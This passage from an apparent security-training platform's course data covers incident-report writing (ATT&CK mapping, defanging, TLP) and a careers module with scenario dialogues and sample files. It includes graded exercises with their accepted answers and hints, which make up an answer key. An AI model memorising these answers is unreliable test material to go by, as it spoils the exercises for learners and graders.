<td>What happened, what does it cost, what do we decide?</td>
<td>One page, no numbers of techniques</td>
</tr>
<tr>
<td>Partner</td>
<td>Does it concern us? What shall we look for?</td>
<td>Way of working, addresses, a table</td>
</tr>
<tr>
<td>Colleague</td>
<td>How do I check it, how do I repair it?</td>
<td>Times, events, files, evidence</td>
</tr>
</tbody></table></div>
<p>So put the page for the management at the front, in words that somebody can repeat in a meeting. The details follow behind it.</p>
<h2 id="s-a-finding-with-att-ck">A finding with ATT&amp;CK</h2>
<p>A technique number is an addition, never the sentence itself. A good finding has five parts:</p>
<blockquote>
<p>At 01:24 <em>(when)</em> the attacker loaded the program <code>kit.exe</code> from 203[.]0[.]113[.]50 <em>(what)</em>, to have his own tool on the laptop <em>(what for)</em> (Ingress Tool Transfer, T1105) <em>(technique)</em>. Evidence: event 4688 on WS-12 <em>(how do we know)</em>.</p>
</blockquote>
<p>Check the numbers before you send them:</p>
<ul>
<li><strong>Twins:</strong> T1021.001 is Remote Desktop <em>inside</em> the network. From the internet it is T1133.</li>
<li><strong>Old numbers:</strong> T1562.001 is T1685 since April 2026.</li>
<li><strong>The version:</strong> write &quot;ATT&amp;CK for Enterprise, version 20.2&quot; once in the report.</li>
</ul>
<p>A table gives the overview. In Markdown it looks like this:</p>
<pre><code>| Time | Technique | Name |
|---|---|---|
| 01:24 | T1105 | Ingress Tool Transfer |
</code></pre>
<p>You do not type it by hand. <code>awk</code> makes it from the CSV file. The first line of the file is the heading, so begin with <code>NR &gt; 1</code>:</p>
<pre><code>( echo &#39;| Time | Technique | Name |&#39;
  echo &#39;|---|---|---|&#39;
  awk -F, &#39;NR &gt; 1 {print &quot;| &quot; $1 &quot; | &quot; $2 &quot; | &quot; $3 &quot; |&quot;}&#39; ~/report/mapping.csv ) &gt; ~/report/table.md
</code></pre>
<h2 id="s-from-the-number-to-the-recommendation">From the number to the recommendation</h2>
<p>&quot;More security&quot; is no recommendation. ATT&amp;CK helps you here as well: every technique page has <strong>mitigations</strong>. Look for one that helps against several steps, and best against the first ones. Then say who does it and until when:</p>
<blockquote>
<p>Remote Desktop is closed for the internet (done). Until 4 December, every remote access needs a second proof (M1032, responsible: IT).</p>
</blockquote>
<h2 id="s-defanging">Defanging</h2>
<p>Addresses of attackers belong in the report, because others must look for them. But a mail program turns them into links, and somebody clicks. So you make them harmless: you <strong>defang</strong> them, you pull their teeth.</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Live</th>
<th>Defanged</th>
</tr>
</thead>
<tbody><tr>
<td>192.0.2.10</td>
<td>192[.]0[.]2[.]10</td>
</tr>
<tr>
<td><a href="http://bad.example/x" target="_blank" rel="noopener noreferrer">http://bad.example/x</a></td>
<td>hxxp://bad[.]example/x</td>
</tr>
</tbody></table></div>
<p><code>sed</code> does it for a whole file:</p>
<pre><code>sed &#39;s/http/hxxp/; s/\\./[.]/g&#39; ~/report/iocs-raw.txt &gt; ~/report/iocs.txt
</code></pre>
<p>(In a normal text you must not change every full stop. There, change only <code>http</code> to <code>hxxp</code>, and the addresses.)</p>
<h2 id="s-who-may-read-it">Who may read it?</h2>
<p>The <strong>Traffic Light Protocol</strong>, or <strong>TLP</strong>, is a short label at the top of a document. It says how far it may go. Version 2.0 comes from FIRST, the world association of incident teams, in 2022:</p>
<div class="md-t"><table>
<thead>
<tr>
<th>Label</th>
<th>May be passed on</th>
</tr>
</thead>
<tbody><tr>
<td><strong>TLP:RED</strong></td>
<td>Not at all. Only for the people who are there</td>
</tr>
<tr>
<td><strong>TLP:AMBER+STRICT</strong></td>
<td>Only inside of your own organisation, to those who need it</td>
</tr>
<tr>
<td><strong>TLP:AMBER</strong></td>
<td>Your own organisation and its clients, to those who need it</td>
</tr>
<tr>
<td><strong>TLP:GREEN</strong></td>
<td>Your community, for example an industry. Not in public</td>
</tr>
<tr>
<td><strong>TLP:CLEAR</strong></td>
<td>Without limits</td>
</tr>
</tbody></table></div>
<p>It is an agreement between people, no lock and no law.</p>
<h2 id="s-how-sure-are-you">How sure are you?</h2>
<p>Three kinds of sentences, and a reader must be able to tell them apart:</p>
<ol>
<li><strong>Known:</strong> &quot;At 01:21 somebody signed in from 198[.]51[.]100[.]77.&quot; There is evidence.</li>
<li><strong>Concluded:</strong> &quot;It is <em>likely</em> that both attacks belong together, <em>because</em> address and tool are the same.&quot; A word for the certainty and a reason.</li>
<li><strong>Unknown:</strong> &quot;We do not know who sits behind it.&quot; This sentence makes the others credible.</li>
</ol>
<p>Avoid <em>certainly</em>, <em>obviously</em> and <em>surely</em>. They stand mostly where the evidence is missing.</p>
<h2 id="s-without-blame">Without blame</h2>
<p>&quot;Martin made a stupid mistake&quot; repairs nothing. And the next one who makes a mistake will say nothing. Write what happened, not who is guilty: &quot;A rule in the router opened the laptop to the internet. Such changes are not checked by a second person.&quot; This is called <strong>blameless</strong>. It is not only kind. It is more exact, because it names the cause.</p>
<h2 id="s-further-reading">Further reading</h2>
<ul>
<li><a href="https://www.first.org/tlp/" target="_blank" rel="noopener noreferrer">FIRST: Traffic Light Protocol, version 2.0</a></li>
<li><a href="https://www.cisa.gov/sites/default/files/2023-01/Best%20Practices%20for%20MITRE%20ATTCK%20Mapping.pdf" target="_blank" rel="noopener noreferrer">CISA: Best Practices for MITRE ATT&amp;CK Mapping (PDF)</a></li>
</ul>
`,module:"24-frameworks"},{schema_version:1,id:"11-jobs",title:"Jobs in security, and how a day feels",summary:"Security is not one job, it is many. Spend a shift in an operations centre, a Tuesday with a penetration tester, and a day with somebody who asks for evidence. Then find out what the job titles really mean.",track:"core",difficulty:"beginner",estimated_minutes:50,tags:["careers","soc analyst","penetration tester","grc","security engineer","incident response","nice framework"],objectives:["Name six fields of work in security and what people do there","Make typical decisions of three jobs","Read a job title critically","Find the work role behind a job in the NICE Framework","Say which kind of work could suit you"],standards:{nist:["SP 800-181r1"]},lesson:"lesson.md",desktop:{machine:"linux",kits:["risk","frames"],apps:["talk","lanes","terminal","roles","dossier","guide"],open:["talk"],banner:!1,notify:{title:"What do they do all day?",body:"Owen: I would like to work in security. But when I read about it, everybody wears a hood and types green letters. You know these people. What do they really do from nine to five?",icon:"talk"},files:[{path:"/home/learner/weeks/README",age:0,content:`One example week each, in minutes. Written down by three people for the career day of the harbour school.
This is what THEIR week looked like. It is no statistic.
`},{path:"/home/learner/weeks/soc-analyst.csv",age:0,content:`activity,minutes
look at alarms,1080
ask colleagues and users,240
write down cases,360
improve rules,210
hand over the shift,150
learn,120
meetings,90
`},{path:"/home/learner/weeks/penetration-tester.csv",age:0,content:`activity,minutes
write the report,780
test,690
prepare and agree on the scope,240
talk with the customer,210
clean up and archive notes,120
learn,210
meetings,60
`},{path:"/home/learner/weeks/grc-analyst.csv",age:0,content:`activity,minutes
talk with departments,660
check evidence,480
write rules and reports,540
answer customers and suppliers,360
meetings,240
learn,60
`},{path:"/home/learner/weeks/night-shift.log",age:0,content:`2026-11-17 22:14 alarm=many-failed-signins result=false reason="user on holiday, forgot password"
2026-11-17 22:51 alarm=hidden-powershell result=false reason="update program"
2026-11-17 23:20 alarm=large-upload result=false reason="backup"
2026-11-17 23:58 alarm=port-scan result=false reason="own scanner"
2026-11-18 00:33 alarm=new-country result=false reason="colleague travels, confirmed by telephone"
2026-11-18 01:12 alarm=many-failed-signins result=real reason="password guessing from the internet, address blocked"
2026-11-18 01:49 alarm=hidden-powershell result=false reason="update program"
2026-11-18 02:26 alarm=new-admin-account result=false reason="planned change, ticket 4471"
2026-11-18 03:05 alarm=malware-found result=real reason="file in quarantine, laptop checked"
2026-11-18 03:40 alarm=large-upload result=false reason="backup"
2026-11-18 04:18 alarm=hidden-powershell result=false reason="update program"
2026-11-18 05:31 alarm=port-scan result=false reason="printer looks for its server"
`}],frames:{lanes:[{id:"who",title:"Whose work is it?",lead:"Twelve pieces of work. Which of the six fields do they belong to?",cols:[{id:"soc",t:"Security operations",sub:"Watch and sort alarms"},{id:"ir",t:"Incident response",sub:"Act when it burns"},{id:"pt",t:"Penetration testing",sub:"Look for holes with permission"},{id:"eng",t:"Security engineering",sub:"Build and run the protection"},{id:"grc",t:"Governance, risk, compliance",sub:"Rules, risks, evidence"},{id:"app",t:"Application security",sub:"Help developers"}],count:!1,cards:[{id:"tri",t:"Decide in ten minutes whether an alarm is real",want:"soc",no:"Who sits in front of the alarms, also at night?"},{id:"hand",t:"Hand over open cases to the next shift",want:"soc",no:"Which of these fields works in shifts?"},{id:"evi",t:"Save the memory of an infected computer",want:"ir",no:"The alarm was real. Who comes now?"},{id:"war",t:"Lead the telephone call with everybody on the day of the attack",want:"ir",no:"Who coordinates when it burns?"},{id:"scope",t:"Agree with a customer what may be attacked, and what not",want:"pt",no:"Who attacks with permission?"},{id:"proof",t:"Show with a harmless example that a hole is real",want:"pt",no:"Who looks for holes for a customer?"},{id:"fw",t:"Set up a firewall, so that the cranes have their own network",want:"eng",no:"Who builds?"},{id:"mfa",t:"Bring the second proof to 400 accounts",want:"eng",no:"This is a building project."},{id:"aud",t:"Prepare the check of an auditor, and collect the evidence",want:"grc",no:"Who deals with rules and proof?"},{id:"sup",t:"Ask a supplier how he protects our data",want:"grc",no:"Contracts, risks, questions."},{id:"rev",t:"Look at new code with a developer, before it goes live",want:"app",no:"Who works side by side with developers?"},{id:"model",t:"Ask in the design of a new app: what could somebody do with it?",want:"app",no:"It is about software that is still being made."}]}],talk:{scenes:[{id:"soc",title:"Early shift",with:"Alison, shift lead",role:"You are a SOC analyst. With",clock:"06:00",intro:"Security operations centre of a company that looks after 60 others. Six screens, bad coffee, good colleagues. The night shift goes home.",pass:1,done:{title:"14:00, end of the shift",clean:`The late shift reads your notes and knows everything. Alison: "That was a good one."

In eight hours you have looked at 38 alarms. Two were real. The most important things you did were asking, writing down, and not deleting anything too early.`,weak:"The late shift calls you at home, because they cannot find out what happened. Try it again: ask, write down, and act by the plan."},nodes:{hand:{who:"Night shift",say:"41 alarms, three still open. One is a sign-in of Lily Bright from Spain at 02:10. She is on holiday there. I think. Good night!",options:[{id:"top",t:"I begin with my own list, from the top.",good:!1,mins:20,to:"known",why:'An open case with "I think" stays open. If it was not her, somebody has been in her mailbox for four hours.'},{id:"check",t:"I look into the calendar, and call her in the morning.",good:!0,mins:15,to:"known",say:"You find it in the calendar: Spain, until Friday. At nine she confirms it.",why:'"I think" is no result. It takes five minutes to turn it into one.'},{id:"close",t:"Holiday, so it is fine. I close the case.",good:!1,mins:2,to:"known",why:"Perhaps. But you have closed it with a guess, and nobody will look again."}]},known:{who:"Alison",say:"Alarm: hidden PowerShell on WS-21. It is the update program again, for the fifth time this week.",options:[{id:"iso",t:"Cut WS-21 off the network, to be safe.",good:!1,mins:30,to:"real",why:"Now somebody cannot work, because of a known update. Safe is something else."},{id:"click",t:"Click it away, everybody knows it.",good:!1,mins:1,to:"real",why:"On the day on which it is not the update program, you will click it away as well."},{id:"note",t:"Check that it is really the update program, note it, and suggest an exception.",good:!0,mins:12,to:"real",say:"Good idea. I will give it to the people who write the rules.",why:"You solve the case, and also the next fifty."}]},real:{who:"Alison",say:"Now look at this. A new administrator account on SRV-4 of a customer, made at 05:52. There is no ticket for it.",options:[{id:"plan",t:"Follow the plan for incidents: inform the response team and the customer, and save the traces.",good:!0,mins:25,to:"boss",say:"The customer knows nothing about this account. It is an attack.",why:"You are not alone, and there is a plan. Whoever follows it at six in the morning makes fewer mistakes."},{id:"del",t:"Delete the account at once.",good:!1,mins:5,to:"boss",why:"Now the attacker knows that you have seen him, and the most important trace is gone."},{id:"wait",t:"Wait until nine. Then somebody is there who knows the server.",good:!1,mins:180,to:"boss",why:"Three hours are a long time for somebody with administrator rights."}]},boss:{who:"Manager of the customer",say:"I hear that we are being hacked! Is it ransomware? Is everything lost?",options:[{id:"calm",t:"Do not worry, everything is under control.",good:!1,mins:5,to:"end",why:"You do not know that. If it is worse, he will never believe you again."},{id:"yes",t:"It looks like ransomware, prepare for the worst.",good:!1,mins:5,to:"end",why:"There is no sign of it. Now he will make decisions out of fear."},{id:"facts",t:"We know of one strange account on one server. We do not know yet how it was made. I will call you again at eight.",good:!0,mins:10,to:"end",say:"Good. Eight o'clock. Thank you.",why:"What you know, what you do not know, and when he will hear from you again."}]},end:{who:"Alison",say:"Nearly two o'clock. The late shift is coming. How do you hand over?",options:[{id:"write",t:"Every open case in writing: what is known, what was done, what is next.",good:!0,mins:30,why:"The late shift was not there. What is not written does not exist."},{id:"talk",t:"I tell them at the coffee machine.",good:!1,mins:5,why:"And at four o'clock, nobody remembers which server it was."}]}}},{id:"pt",title:"A tester's Tuesday",with:"Karen, senior tester",role:"You are a penetration tester. With",clock:"09:00",intro:"Second day of a test for a shop on the internet. The contract says which systems you may touch, and until when. More about it in the module Pentest methodology.",pass:1,done:{title:"17:30, end of the day",clean:`Three findings, all with proof, and nobody at the customer had a bad day because of you.

You have attacked for perhaps three hours. The rest was agreeing, writing and talking. Whoever likes only the attacking will not be happy here for long.`,weak:'Karen: "We have to talk. In this job, trust is everything that we sell." Try it again: stay inside of the permission, show as little as necessary, and write it down.'},nodes:{scope:{who:"Customer, by telephone",say:"Good morning! While you are at it: could you also have a quick look at the server of our sister company? It is only one address.",options:[{id:"yes",t:"Of course, one address more does not matter.",good:!1,mins:60,to:"hole",why:"The sister company has not agreed to anything. This would be an attack without permission."},{id:"paper",t:"Gladly, when we have it in writing, also from the sister company. I will send you the form.",good:!0,mins:10,to:"hole",say:"Oh. Yes, of course. That makes sense.",why:"Only in writing, and only from the owner. It protects both sides."},{id:"no",t:"No, that is not in the contract. Goodbye.",good:!1,mins:2,to:"hole",why:"Right in the matter. But the customer wanted to pay for more work, and now he is annoyed."}]},hole:{who:"Karen",say:"You have found a hole: with a changed number in the address, one sees the orders of other customers. What do you do now?",options:[{id:"all",t:"Download all orders, so that the customer sees how bad it is.",good:!1,mins:45,to:"slow",why:"Now you have the data of thousands of people on your laptop. The proof needed two of them."},{id:"two",t:"Show it with two test accounts, take a picture, and stop.",good:!0,mins:25,to:"slow",why:"The smallest proof is the best one."},{id:"later",t:"Write it into the report in three weeks. It is not our problem.",good:!1,mins:5,to:"slow",why:"Everybody can use this hole today. Serious things are reported at once."}]},slow:{who:"Customer, by telephone",say:"The shop is very slow since half past eleven. Is that you?",options:[{id:"stop",t:"I stop everything at once and look into my notes. I will call you in ten minutes.",good:!0,mins:15,to:"rate",say:"It was not you, our backup had started. But thank you for the quick answer!",why:"First stop, then look. And only somebody with notes can answer this question."},{id:"deny",t:"That cannot be us.",good:!1,mins:1,to:"rate",why:"Do you know that? You are attacking this system at the moment."},{id:"quick",t:"I will be finished in half an hour, then it will be quicker again.",good:!1,mins:30,to:"rate",why:"The customer loses money every minute, and you decide that for him."}]},rate:{who:"Customer, in the afternoon",say:'The hole with the orders ... could you write "medium" instead of "high"? My boss gets so angry.',options:[{id:"med",t:"No problem, I change it.",good:!1,mins:5,why:"Then the boss decides with a wrong number, and it carries your name."},{id:"hard",t:"We never discuss our ratings.",good:!1,mins:5,why:"Perhaps he knows something that you do not know. Listen, and stay with the facts."},{id:"why2",t:"The rating stays, and I explain why. But I will add that you repaired it within a day.",good:!0,mins:20,say:"That helps me. Thank you.",why:"The facts stay. What puts the customer in a good light may stand there too, if it is true."}]}}},{id:"grc",title:"A day of questions",with:"Helen, head of risk",role:"You work in governance, risk and compliance. With",clock:"08:30",intro:"An insurance company with 900 people. In six weeks, an auditor comes. No terminal today, but many conversations.",pass:1,done:{title:"17:00, end of the day",clean:`You have not touched a single server today, and the company is safer than this morning. A risk has an owner now, a rule can be read, and a decision was made.

This work needs people who listen, ask again and write clearly.`,weak:'Helen: "On paper everything looks good. But is it true?" Try it again: ask for evidence, and make it easy for people to do the right thing.'},nodes:{proof:{who:"Head of a department",say:"Do we take away the rights of people who leave? Yes, of course. We always do that. You can tick it.",options:[{id:"tick",t:"Thank you! I tick it.",good:!1,mins:5,to:"rule",why:"The auditor will ask for an example. Then you will both look bad."},{id:"show",t:"Good. Could we look at the last three people who left?",good:!0,mins:40,to:"rule",say:"Er ... one account is still open. Good that we have looked.",why:"Friendly, concrete, and with real examples. So you find out how it really is."},{id:"doubt",t:"I do not believe that. Prove it.",good:!1,mins:15,to:"rule",why:"You may think so. But next time, nobody will tell you anything."}]},rule:{who:"Helen",say:"Our rules for passwords have 38 pages. Nobody has read them. What do we do?",options:[{id:"sign",t:"Everybody must sign that he has read them.",good:!1,mins:30,to:"crane",why:"Now you have 900 signatures, and still nobody has read them."},{id:"short",t:"One page for everybody, written with two people from the departments. The details go into the appendix.",good:!0,mins:60,to:"crane",why:"A rule that nobody understands protects nobody."},{id:"more",t:"Add a chapter about why passwords are important.",good:!1,mins:60,to:"crane",why:"Page 39 will not be read either."}]},crane:{who:"Head of production",say:"The old control of the printing machine cannot be updated. If you forbid it, we stand still for four months.",options:[{id:"forbid",t:"Rules are rules. It must be switched off.",good:!1,mins:10,to:"report",why:"You have reduced one risk and made a much larger one."},{id:"look",t:"Then we did not see it.",good:!1,mins:5,to:"report",why:"A risk that nobody knows is still a risk. And now it is yours."},{id:"accept",t:"We write it down: its own network, a date for the new one, and you as the owner sign it.",good:!0,mins:45,to:"report",say:"I can live with that.",why:"An exception with protection, with an end and with a name."}]},report:{who:"Management",say:"You have ten minutes. What do we have to know?",options:[{id:"decide",t:"Two risks need a decision today: what they could cost, what the repair costs, and what I recommend.",good:!0,mins:10,say:"Clear. We take the first one now, the second one in January.",why:"They are there to decide. Give them what they need for it."},{id:"colour",t:"I show them all 214 points in green, yellow and red.",good:!1,mins:10,why:"After point 12, nobody listens any more."},{id:"fine",t:"Everything is on a good way.",good:!1,mins:1,why:"Then why are you there?"}]}}},{id:"me",title:"What suits me?",with:"Your own thoughts",role:"No right or wrong here. With",intro:"Four questions, without a score. They do not test anything. They only show you which day sounded good to you.",done:{title:"And now?",clean:`Do not take it too seriously. People change their field, many of them several times. Everything that you learn in one of them helps in the others.

The best next step: talk to somebody who does this work, and ask how the last bad day was.`},nodes:{puzzle:{who:"You",say:"A strange problem on the screen. What do I feel?",options:[{id:"dig",t:"I want to know why, even if it takes until midnight.",to:"people",say:"Investigating: incident response, forensics, penetration testing."},{id:"fix",t:"I want it to run again, and never happen a second time.",to:"people",say:"Building: security engineering, operations."},{id:"who",t:"I ask myself whom it concerns, and what it means for them.",to:"people",say:"Understanding: risk, compliance, awareness."}]},people:{who:"You",say:"How much do I want to talk to other people at work?",options:[{id:"much",t:"A lot. I like to explain and to convince.",to:"rhythm",say:"Good for governance, consulting, training, and for leading incidents."},{id:"some",t:"Some, but I also need hours with nobody around.",to:"rhythm",say:"Good for testing, engineering, detection."},{id:"team",t:"Mostly with my own team.",to:"rhythm",say:"Good for operations and engineering."}]},rhythm:{who:"You",say:"What about the hours?",options:[{id:"shift",t:"Shifts are fine. I like it when work is over at the end of the shift.",to:"write",say:"An operations centre works like that, and it is a frequent way in."},{id:"call",t:"I would rather be called at night now and then than work in shifts.",to:"write",say:"Incident response and engineering know this well."},{id:"day",t:"Regular days, please.",to:"write",say:"Governance, application security, and many internal teams."}]},write:{who:"You",say:"And writing?",options:[{id:"like",t:"I like it when a text becomes clear.",say:"Then you have an advantage everywhere, and most of all in testing and governance."},{id:"must",t:"I do it because it must be done.",say:"Honest. It gets easier with practice, and no field in security is without it."}]}}}]}},risk:{dossier:{title:"What stands behind the title?",judge:"What is it really?",empty:"Choose an advertisement.",items:[{id:"ninja",name:'"Cyber Ninja"',sub:"Tidal Cloud Services",tabs:[{t:"Tasks",body:`- You watch the alarms of our customers and decide what is urgent
- You write down every case, and hand over to the next shift
- You suggest improvements for our rules
- Early, late and night shifts`}],ask:[{id:"d",label:"Which field is it?",options:["Security operations","Penetration testing","Security engineering","Governance, risk, compliance","Not a security job, or only a small part of it"],want:["Security operations"],yes:"A normal, good job in an operations centre. Only the title is silly.",no:"Alarms, cases, shifts. Where did you see this today?"}]},{id:"engineer",name:'"Security Engineer"',sub:"Bay Logistics",tabs:[{t:"Tasks",body:`- You answer questionnaires of our customers about security
- You prepare the yearly audit and collect the evidence
- You keep the list of risks, and talk with the departments
- You write our rules`}],ask:[{id:"d",label:"Which field is it?",options:["Security operations","Penetration testing","Security engineering","Governance, risk, compliance","Not a security job, or only a small part of it"],want:["Governance, risk, compliance"],yes:"Engineer stands in the title, but there is nothing to build here. Read the tasks, not the title.",no:"Is anything being built in these four lines?"}]},{id:"expert",name:'"IT Security Expert"',sub:"A shop with 30 people",tabs:[{t:"Tasks",body:`- You look after printers, telephones and 30 laptops
- You are the contact for the people in the shop
- You also take care of the firewall and the antivirus
- You order new devices`}],ask:[{id:"d",label:"Which field is it?",options:["Security operations","Penetration testing","Security engineering","Governance, risk, compliance","Not a security job, or only a small part of it"],want:["Not a security job, or only a small part of it"],yes:"It is IT support. That is a respectable job, and a frequent way into security. But you should know it beforehand.",no:"How many of the four lines are about security?"}]}]}}},checks:[{id:"who",title:"Twelve pieces of work, six fields. Sort them on the **Sorting Board**",type:"simulated_state",condition:"lane.who == ok",see:{t:"Not one job, but many",id:"s-not-one-job-but-many"},near:[{k:"if",cond:"lane.who.n >= 10",html:"Nearly. Look at the red cards."},{k:"if",cond:"lane.who.evi == soc",html:"Operations found out that it is real. Now somebody comes who saves the evidence."}],hints:["Shifts and alarms belong to operations. The day of the attack belongs to response.","Building is engineering, questions and evidence are GRC, code and design are application security.","Decide, hand over: operations. Memory, telephone call: response. Agree, harmless example: testing. Firewall, second proof: engineering. Auditor, supplier: GRC. New code, design: application security."],learnHtml:"Owen thinks that everybody in security attacks something. Show him what really has to be done. Twelve pieces of work, and each of the six fields gets two of them. Ask for each card: does somebody watch, act, test, build, ask, or help developers?",answer:{steps:["Decide, hand over: operations.","Memory, telephone call: response.","Agree, harmless example: testing.","Firewall, second proof: engineering.","Auditor, supplier: GRC.","New code, design: application security."]},titleHtml:"Twelve pieces of work, six fields. Sort them on the <strong>Sorting Board</strong>"},{id:"soc",title:"Work an early shift in a security operations centre: **Talk**, first tab. At most one weak decision",type:"simulated_state",condition:"talk.soc == done && talk.soc.result ~ /clean|fine/",see:{t:"Three days",id:"s-three-days"},near:[{k:"if",cond:"talk.soc.result == weak",html:"There were too many weak decisions. Press <code>Start again</code> and read the reasons."},{k:"if",cond:"talk.soc.bad >= 1",html:"One weak decision is allowed. Think about what the next shift needs."}],hints:["Read exactly. &quot;I think&quot; and &quot;for the fifth time&quot; are words that should make you curious.","Check instead of believing. Follow the plan. Say what you know and what you do not know. Write it down.","Calendar and call. Check, note, suggest an exception. Follow the plan for incidents. &quot;We know of one strange account ...&quot;. Every open case in writing."],learnHtml:"Six in the morning. You sit down, the night shift goes home, and three cases are open. In every situation, choose what you would do. After your choice you see what follows from it. One weak decision is allowed.",answer:{steps:["Calendar and call.","Check, note, suggest an exception.","Follow the plan for incidents. &quot;We know of one strange account ...&quot;.","Every open case in writing."]},titleHtml:"Work an early shift in a security operations centre: <strong>Talk</strong>, first tab. At most one weak decision"},{id:"real",title:"In `~/weeks/night-shift.log` stand the alarms of one night. How many of them were real?",type:"answer_submitted",prompt:"Number",accept:["2","two"],see:{t:"Three days",id:"s-three-days"},near:[{k:"ans",v:"12",html:"These are all alarms. How many were real?"},{k:"ans",v:"10",html:"These were the false ones."},{k:"prog",name:"grep"}],hints:["Each line has <code>result=false</code> or <code>result=real</code>.","<code>grep result=real ~/weeks/night-shift.log</code>","<strong>2</strong> of 12 were real. But the others had to be checked as well."],learnHtml:"How does such a night look in numbers? The log has twelve alarms, each with its result and the reason. Remember this number when somebody tells you that his alarm system never makes a mistake.",answer:{v:"2"},titleHtml:"In <code>~/weeks/night-shift.log</code> stand the alarms of one night. How many of them were real?"},{id:"pt",title:"Now a Tuesday as a penetration tester: second tab",type:"simulated_state",condition:"talk.pt == done && talk.pt.result ~ /clean|fine/",see:{t:"Three days",id:"s-three-days"},near:[{k:"if",cond:"talk.pt.result == weak",html:"Too many weak decisions. Press <code>Start again</code>. Ask yourself: may I, must I, and can I prove it?"},{k:"if",cond:"talk.pt.bad >= 1",html:"One weak decision is allowed. Take your time for the next one."}],hints:["Who has the right to give you permission for a server?","As little proof as possible. When something is slow, first stop, then look. And a rating is no matter of politeness.","Only in writing, two test accounts, stop everything at once, the rating stays and is explained."],learnHtml:"Second day, another chair. You are allowed to attack, and everybody thinks that this is the interesting part. But look at which decisions really matter on this day. Nearly all of them are about people.",answer:{steps:["Only in writing, two test accounts, stop everything at once, the rating stays and is explained."]},titleHtml:"Now a Tuesday as a penetration tester: second tab"},{id:"most",title:"On what did the penetration tester spend the most time in her example week?",detail:"`~/weeks/penetration-tester.csv`",type:"answer_submitted",prompt:"Activity",accept:["write the report","writing the report","the report","report"],see:{t:"Three days",id:"s-three-days"},near:[{k:"ans",v:"test",html:"This comes second. Sort by the minutes, as numbers."},{k:"prog",name:"sort"}],hints:["The second column has the minutes. Sort by it.","<code>sort -t, -k2 -n ~/weeks/penetration-tester.csv</code>","At the end stands <strong>write the report</strong>, with 780 minutes. Testing itself had 690."],learnHtml:"The tester has written down her week for the career day of a school. Seven activities, with their minutes. What do you expect at the top? Then look.",answer:{v:"write the report"},titleHtml:"On what did the penetration tester spend the most time in her example week?",detailHtml:"<code>~/weeks/penetration-tester.csv</code>"},{id:"grc",title:"Third day: governance, risk and compliance",type:"simulated_state",condition:"talk.grc == done && talk.grc.result ~ /clean|fine/",see:{t:"Three days",id:"s-three-days"},near:[{k:"if",cond:"talk.grc.result == weak",html:"Too many weak decisions. Press <code>Start again</code>."},{k:"if",cond:"talk.grc.bad >= 1",html:"One weak decision is allowed. Ask yourself: does this make the company safer, or only the paper nicer?"}],hints:["Which answer shows how it really is, without making an enemy?","Rules should be short. Exceptions need protection, an end and a name. And the management wants to decide something.","Look at the last three people. One page. Own network, a date, and a signature. Two risks that need a decision."],learnHtml:"Third day, and no terminal at all. Many people think that this work is only paper. Look at what happens when somebody asks well. And notice how a friendly question brings more to light than a hard one.",answer:{steps:["Look at the last three people.","One page.","Own network, a date, and a signature.","Two risks that need a decision."]},titleHtml:"Third day: governance, risk and compliance"},{id:"titles",title:"Three job titles that say little. What is really behind them?",detail:"**What stands behind the title?**",type:"simulated_state",condition:"case.solved == 3",see:{t:"Titles are advertisement",id:"s-titles-are-advertisement"},near:[{k:"if",cond:"case.engineer == open",html:"Is anything being built there? Four times it is about questions, evidence and rules."},{k:"if",cond:"case.solved == 2",html:"Two are right. Read the tasks of the last one, not the title."}],hints:["Open <code>What stands behind the title?</code>.","Alarms and shifts. Questionnaires and audits. Printers and telephones.","Ninja: security operations. Engineer: governance, risk, compliance. Expert: not a security job, or only a small part of it."],learnHtml:"Three advertisements, three beautiful titles. Cover the title with your hand and read only the tasks. Which verbs stand there? Then you know what you would do all day.",answer:{steps:["Ninja: security operations.","Engineer: governance, risk, compliance.","Expert: not a security job, or only a small part of it."]},titleHtml:"Three job titles that say little. What is really behind them?",detailHtml:"<strong>What stands behind the title?</strong>"},{id:"nice",title:"Titles are chosen by companies. The NICE Framework has common names. Which work role has the task *Perform authorized penetration testing on enterprise network assets*?",detail:"**Work Roles**, category Protection and Defense",type:"answer_submitted",prompt:"Name or number",accept:["vulnerability analysis","PD-WRL-007"],see:{t:"Common names for work",id:"s-common-names-for-work"},near:[{k:"ans",v:"PD-WRL-001",html:"This is Defensive Cybersecurity, the role that watches. Who looks for weaknesses?"},{k:"ans",v:"penetration tester",html:"There is no role with this name. In which role does the task stand?"}],hints:["Choose the category <code>PD</code>, Protection and Defense. Open the roles and read their tasks.","Which role sounds like looking for weaknesses?","<strong>Vulnerability Analysis</strong>, PD-WRL-007. The task has the number T1091."],learnHtml:"Now the common language. In the window Work Roles are all 42 roles of the NICE Framework. A role called penetration tester does not exist. But the work must stand somewhere. It is about finding holes in systems.",answer:{v:"vulnerability analysis"},titleHtml:"Titles are chosen by companies. The NICE Framework has common names. Which work role has the task <em>Perform authorized penetration testing on enterprise network assets</em>?",detailHtml:"<strong>Work Roles</strong>, category Protection and Defense"},{id:"soc2",title:"And which work role fits the early shift best: validating network alerts, finding their causes?",type:"answer_submitted",prompt:"Name or number",accept:["defensive cybersecurity","PD-WRL-001"],see:{t:"Common names for work",id:"s-common-names-for-work"},near:[{k:"ans",v:"PD-WRL-003",html:"Incident Response comes when the alarm is real. Who validates the alarms before that?"}],hints:["It stands in the same category, PD.","Its name begins with the opposite of attacking.","<strong>Defensive Cybersecurity</strong>, PD-WRL-001."],learnHtml:"Remember the early shift: alarms, causes, real or not. Look for the role with such tasks. In the list of tasks you will find sentences such as &quot;Validate network alerts&quot; and &quot;Determine causes of network alerts&quot;.",answer:{v:"defensive cybersecurity"},titleHtml:"And which work role fits the early shift best: validating network alerts, finding their causes?"},{id:"grc2",title:"The day of questions, with controls and evidence: open the page of the role *Security Control Assessment*",type:"simulated_state",condition:"nice.OG-WRL-012",see:{t:"Common names for work",id:"s-common-names-for-work"},near:[{k:"if",cond:"nice.cat.OG",html:"The category is right. Look for Security Control Assessment in the list."}],hints:["Category <code>OG</code>, Oversight and Governance.","Or write <code>control</code> into the search field.","Open <code>Security Control Assessment</code>, OG-WRL-012."],learnHtml:"The third day has a role as well, even several. One of them checks whether protection really works, and collects the evidence for it. It does not stand under Protection, but where companies are steered.",answer:{steps:["Open <code>Security Control Assessment</code>, OG-WRL-012."]},titleHtml:"The day of questions, with controls and evidence: open the page of the role <em>Security Control Assessment</em>"},{id:"me",title:"Last tab of **Talk**: four questions to yourself. There is no wrong answer",type:"simulated_state",condition:"talk.me == done",see:{t:"How people get there",id:"s-how-people-get-there"},near:[{k:"if",cond:"talk.open == me",html:"Go on until the end, there are four questions."}],hints:["Open the tab <code>What suits me?</code> in the window Talk.","Answer all four questions, and read the short sentence after each of them.","Any 